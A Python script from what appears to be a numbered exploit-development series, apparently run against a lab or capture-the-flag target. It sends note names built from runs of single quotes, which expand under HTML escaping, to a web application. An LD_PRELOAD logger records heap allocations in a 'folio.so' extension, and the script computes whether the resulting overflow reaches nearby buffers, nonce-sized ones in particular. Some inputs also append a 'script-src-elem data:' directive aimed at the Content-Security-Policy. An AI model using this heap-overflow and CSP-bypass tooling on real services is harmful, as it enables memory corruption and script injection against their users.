#!/usr/bin/env python3
from __future__ import annotations

import collections
import importlib.util
import json
import re
from pathlib import Path


ROOT = Path(__file__).resolve().parent
JSON_OUT = ROOT / "74_preload_reachability_sweep.json"
TEXT_OUT = ROOT / "74_preload_reachability_sweep.out"


def load_module(filename: str, name: str):
    spec = importlib.util.spec_from_file_location(name, ROOT / filename)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {filename}")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


probe72 = load_module("72_ldpreload_folio_alloc_logger.py", "probe72")


LINE_RE = re.compile(
    r"seq=(?P<seq>\d+) pid=(?P<pid>\d+) func=(?P<func>\S+) a=(?P<a>\d+) ret=(?P<ret>\S+) "
    r"p1=(?P<p1>\S+) p2=(?P<p2>\S+) caller=(?P<caller>\S+) file=(?P<file>\S+) sym=(?P<sym>\S+)"
)


def ptr_int(s: str) -> int | None:
    if not s or s == "(nil)" or not s.startswith("0x"):
        return None
    return int(s, 16)


def parse_log(raw: str) -> list[dict]:
    events = []
    for line in raw.splitlines():
        m = LINE_RE.search(line)
        if not m:
            continue
        d = m.groupdict()
        d["seq"] = int(d["seq"])
        d["a"] = int(d["a"])
        d["ret_int"] = ptr_int(d["ret"])
        events.append(d)
    return events


def escaped_len(data: bytes) -> int:
    total = 0
    for b in data:
        if b == ord("&"):
            total += 5
        elif b == ord("<"):
            total += 4
        elif b == ord(">"):
            total += 4
        elif b == ord('"'):
            total += 6
        elif b == ord("'"):
            total += 6
        else:
            total += 1
    return total


def build_cases() -> list[tuple[str, bytes]]:
    quote_counts = [0, 1, 2, 3, 4, 5, 6, 8, 12, 16, 24, 32, 48, 64, 96, 128, 160, 192, 224, 256, 320, 384, 448, 512, 518]
    cases: list[tuple[str, bytes]] = []
    for q in quote_counts:
        if q <= 520:
            cases.append((f"quotes_only_q{q:03d}", b"'" * q))
        if q + 2 <= 520:
            cases.append((f"quotes_len1800_q{q:03d}", b"'" * q + (0x1800).to_bytes(2, "little")))
    for q in [4, 16, 64, 160, 384]:
        tail = b"A; script-src-elem data:; x"
        if q + len(tail) <= 520:
            cases.append((f"quotes_directive_q{q:03d}", b"'" * q + tail))
    return cases


def analyze_log(label: str, name: bytes, status: int, error: str | None, headers: dict, raw_log: str) -> dict:
    events = parse_log(raw_log)
    folio = [e for e in events if e["file"] == "folio.so" and e["func"] == "_emalloc"]
    if len(folio) < 3 or folio[0]["ret_int"] is None:
        return {
            "label": label,
            "status": status,
            "error": error,
            "event_count": len(events),
            "folio_event_count": len(folio),
            "analysis_error": "missing folio allocation trio",
        }
    name_alloc, memo_alloc, reserve_alloc = folio[:3]
    name_ptr = name_alloc["ret_int"]
    esc = escaped_len(name)
    write_end_delta = 0x18 + esc + 1
    pre_reachable = []
    pre_nonce_sized = []
    for e in events:
        if e["seq"] >= name_alloc["seq"] or e["func"] != "_emalloc" or e["ret_int"] is None:
            continue
        delta = e["ret_int"] - name_ptr
        item = {
            "seq": e["seq"],
            "size": e["a"],
            "delta": delta,
            "file": e["file"],
            "sym": e["sym"],
            "ret": e["ret"],
        }
        if 0 < delta <= write_end_delta:
            pre_reachable.append(item)
        if 48 <= e["a"] <= 80:
            item = dict(item)
            item["in_span"] = 0 < delta <= write_end_delta
            pre_nonce_sized.append(item)
    memo_delta = memo_alloc["ret_int"] - name_ptr if memo_alloc["ret_int"] is not None else None
    reserve_delta = reserve_alloc["ret_int"] - name_ptr if reserve_alloc["ret_int"] is not None else None
    return {
        "label": label,
        "status": status,
        "error": error,
        "normal_nonce": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", headers.get("Content-Security-Policy", ""))),
        "event_count": len(events),
        "raw_len": len(name),
        "escaped_len": esc,
        "name_alloc_size": name_alloc["a"],
        "write_end_delta": write_end_delta,
        "estimated_overflow": max(0, write_end_delta - name_alloc["a"]),
        "memo_delta": memo_delta,
        "memo_in_span": memo_delta is not None and 0 <= memo_delta <= write_end_delta,
        "reserve_delta": reserve_delta,
        "reserve_in_span": reserve_delta is not None and 0 <= reserve_delta <= write_end_delta,
        "pre_reachable_count": len(pre_reachable),
        "pre_reachable_first": pre_reachable[:8],
        "pre_nonce_sized_reachable": [e for e in pre_nonce_sized if e["in_span"]],
        "nearest_pre_nonce_sized": sorted(pre_nonce_sized, key=lambda e: abs(e["delta"]))[:5],
    }


def main() -> int:
    probe72.ensure_dist_and_image()
    compile_info = probe72.compile_preload()
    start_info = probe72.start_stack()
    results = []
    try:
        for idx, (label, name) in enumerate(build_cases()):
            loc = probe72.create_note(name, b"", f"codex74-{idx}")
            probe72.clear_log()
            status, headers, _body = probe72.req(loc + "&" + probe72.urllib.parse.urlencode({"carry": "CARRY74"}), timeout=5)
            raw_log = probe72.read_log()
            results.append(analyze_log(label, name, status, headers.get("X-Codex-Error"), headers, raw_log))
    finally:
        probe72.stop_stack()

    reachable_nonce = [r for r in results if r.get("pre_nonce_sized_reachable")]
    reachable_any = [r for r in results if r.get("pre_reachable_count")]
    memo_hits = [r["label"] for r in results if r.get("memo_in_span")]
    disconnects = [r["label"] for r in results if r.get("status") == 0]
    summary = {
        "compile": compile_info,
        "start": start_info,
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r.get("status")) for r in results)),
        "disconnects": disconnects,
        "memo_hits": memo_hits,
        "reachable_any_count": len(reachable_any),
        "reachable_nonce_sized_count": len(reachable_nonce),
        "reachable_nonce_sized": reachable_nonce,
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))

    lines = [
        "# preload reachability sweep",
        f"case_count={summary['case_count']} status_counts={summary['status_counts']} "
        f"memo_hits={len(memo_hits)} reachable_any={len(reachable_any)} "
        f"reachable_nonce_sized={len(reachable_nonce)} disconnects={len(disconnects)}",
    ]
    if reachable_nonce:
        lines.append("reachable_nonce_sized_labels=" + ",".join(r["label"] for r in reachable_nonce))
    for r in results:
        if r.get("pre_nonce_sized_reachable") or r.get("memo_in_span") or r.get("status") == 0:
            lines.append(
                f"{r['label']}: status={r.get('status')} raw={r.get('raw_len')} esc={r.get('escaped_len')} "
                f"alloc={r.get('name_alloc_size')} write_end={r.get('write_end_delta')} "
                f"overflow={r.get('estimated_overflow')} memo_delta={r.get('memo_delta')} "
                f"memo_hit={r.get('memo_in_span')} pre_reach={r.get('pre_reachable_count')} "
                f"nonce_reach={r.get('pre_nonce_sized_reachable')} nearest_nonce={r.get('nearest_pre_nonce_sized')}"
            )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
